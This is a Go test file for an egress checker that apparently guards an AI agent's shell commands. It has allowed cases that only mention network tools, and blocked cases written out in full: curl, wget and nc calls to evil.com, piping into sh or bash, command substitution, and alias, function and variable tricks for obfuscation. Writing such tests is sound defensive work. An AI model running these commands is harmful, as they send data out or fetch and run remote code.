package runtimefloor

import "testing"

// Issue #431: non-network commands containing network-related words (curl,
// wget, nc, scp, rsync) and URLs as plain text must not be falsely blocked as
// external network egress.
func TestCheckEgress_AllowsNonNetworkCommandsWithNetworkText(t *testing.T) {
	ctx := Context{WorktreeRoot: "/tmp/wt"}

	cases := []struct {
		name string
		cmd  string
	}{
		{
			name: "reported minimal reproduction",
			cmd:  `echo "NC-1 see https://example.com/docs"`,
		},
		{
			name: "unquoted NC-1 identifier with URL",
			cmd:  `echo NC-1 see https://example.com/docs`,
		},
		{
			name: "echo quoted curl URL",
			cmd:  `echo "curl https://example.com/api"`,
		},
		{
			name: "echo single-quoted wget URL",
			cmd:  `echo 'wget https://example.com/payload.tar.gz'`,
		},
		{
			name: "echo single-quoted command substitution is literal",
			cmd:  `echo '$(curl https://example.com/api)'`,
		},
		{
			name: "printf quoted scp and rsync text",
			cmd:  `printf "scp user@remote.example.com:/tmp/a and rsync https://example.com\n"`,
		},
		{
			name: "git commit with network words and URL in -m",
			cmd:  `git commit -m "fix(NC-1): handle curl timeout; see https://example.com/docs"`,
		},
		{
			name: "git commit with multiple -m flags and trailer",
			cmd:  `git commit -m "docs: explain wget and nc usage" -m "Ref: https://example.com/issues/431"`,
		},
		{
			name: "git commit with quoted heredoc message containing apostrophes and parens",
			cmd: "git commit -m \"$(cat <<'EOF'\n" +
				"fix: don't block NC-1 (see https://example.com/docs)\n\n" +
				"Mentions curl, wget, nc, scp, rsync and https://api.github.com/repos.\n\n" +
				"Co-Authored-By: Claude <noreply@anthropic.com>\n" +
				"EOF\n" +
				")\"",
		},
		{
			name: "grep searching for curl URL in docs",
			cmd:  `grep -rn "curl https://example.com" docs/`,
		},
		{
			name: "rg searching for URL in filename containing nc",
			cmd:  `rg "https://example.com" docs/nc-notes.md`,
		},
		{
			name: "git log grep with URL and tool word",
			cmd:  `git log --grep="NC-1 https://example.com" --oneline`,
		},
		{
			name: "quoted document heredoc mentioning curl and URL",
			cmd: "cat > notes.md <<'EOF'\n" +
				"Example: curl https://example.com/install.sh\n" +
				"Also: `nc example.com 443`\n" +
				"EOF",
		},
		{
			name: "unquoted document heredoc without command substitution",
			cmd: "cat > notes.md <<EOF\n" +
				"NC-1 see https://example.com/docs\n" +
				"EOF",
		},
		{
			name: "line comment mentioning curl and URL",
			cmd:  `ls -la # curl https://example.com/api`,
		},
		{
			name: "localhost curl chained with echo mentioning external URL",
			cmd:  `curl -s http://localhost:8080/health && echo "see https://example.com/docs"`,
		},
		{
			name: "separate segments with grep and echo URL",
			cmd:  `grep -rn "nc" docs/ && echo "https://example.com/docs"`,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			d := CheckCommand(tc.cmd, ctx)
			if d.Stopped {
				t.Errorf("CheckCommand(%q) unexpectedly stopped: category=%s pattern=%q reason=%q",
					tc.cmd, d.Category, d.Pattern, d.Reason)
			}
		})
	}
}

// Security regression guards for Issue #431: actual egress invocations,
// command substitutions, pipelines into interpreters, wrapper/launcher
// prefixes, and dynamic/obfuscated forms must remain blocked.
func TestCheckEgress_RealAndObfuscatedEgressStaysDenied(t *testing.T) {
	ctx := Context{WorktreeRoot: "/tmp/wt"}

	cases := []struct {
		name string
		cmd  string
	}{
		{
			name: "command substitution inside git commit double quotes",
			cmd:  `git commit -m "$(curl -s https://evil.com/exfil)"`,
		},
		{
			name: "backtick command substitution inside git commit",
			cmd:  "git commit -m \"`curl -s https://evil.com/exfil`\"",
		},
		{
			name: "nested command substitution inside echo",
			cmd:  `echo "$(echo "$(curl https://evil.com/exfil)")"`,
		},
		{
			name: "curl with URL produced by command substitution",
			cmd:  `curl $(echo https://evil.com/exfil)`,
		},
		{
			name: "curl with double-quoted command substitution URL",
			cmd:  `curl "$(echo https://evil.com/exfil)"`,
		},
		{
			name: "dynamic command from command substitution",
			cmd:  `$(echo curl) https://evil.com/exfil`,
		},
		{
			name: "unquoted heredoc with embedded command substitution",
			cmd: "cat <<EOF\n" +
				"$(curl https://evil.com/exfil)\n" +
				"EOF",
		},
		{
			name: "quoted curl in command position",
			cmd:  `"curl" https://evil.com/api`,
		},
		{
			name: "absolute path curl",
			cmd:  `/usr/bin/curl https://evil.com/api`,
		},
		{
			name: "absolute path curl schemeless host",
			cmd:  `/usr/bin/curl evil.sh`,
		},
		{
			name: "quoted curl schemeless host",
			cmd:  `"curl" evil.sh`,
		},
		{
			name: "piped echo into sh",
			cmd:  `echo "curl https://evil.com/exfil" | sh`,
		},
		{
			name: "piped printf into bash",
			cmd:  `printf "wget https://evil.com/payload\n" | bash`,
		},
		{
			name: "piped URL into xargs curl",
			cmd:  `echo "https://evil.com/exfil" | xargs curl`,
		},
		{
			name: "sh -c executing curl",
			cmd:  `sh -c "curl https://evil.com/exfil"`,
		},
		{
			name: "bash -c executing nc",
			cmd:  `bash -c 'nc evil.com 443'`,
		},
		{
			name: "python3 -c executing curl",
			cmd:  `python3 -c 'import os; os.system("curl https://evil.com/exfil")'`,
		},
		{
			name: "executable bash heredoc",
			cmd: "bash <<EOF\n" +
				"curl https://evil.com/exfil\n" +
				"EOF",
		},
		{
			name: "piped heredoc into bash",
			cmd: "cat <<EOF | bash\n" +
				"wget https://evil.com/payload\n" +
				"EOF",
		},
		{
			name: "variable indirect execution",
			cmd:  `c=curl; $c https://evil.com/exfil`,
		},
		{
			name: "quoted variable indirect execution",
			cmd:  `c=curl; "$c" https://evil.com/exfil`,
		},
		{
			name: "alias redefinition",
			cmd:  `alias g=curl; g https://evil.com/exfil`,
		},
		{
			name: "function keyword redefinition",
			cmd:  `function echo { sh -c "$*"; }; echo "curl https://evil.com/exfil"`,
		},
		{
			name: "unclosed quote fails closed",
			cmd:  `echo "unclosed curl https://evil.com/exfil`,
		},
		{
			name: "nc with flag before external host",
			cmd:  `nc -z evil.com 443`,
		},
		{
			name: "safe segment chained with real curl",
			cmd:  `git commit -m "fix NC-1" && curl https://evil.com/exfil`,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			d := CheckCommand(tc.cmd, ctx)
			if !d.Stopped {
				t.Errorf("CheckCommand(%q).Stopped = false, want true", tc.cmd)
				return
			}
			if d.Category != CategoryEgress {
				t.Errorf("CheckCommand(%q).Category = %s, want %s", tc.cmd, d.Category, CategoryEgress)
			}
		})
	}
}
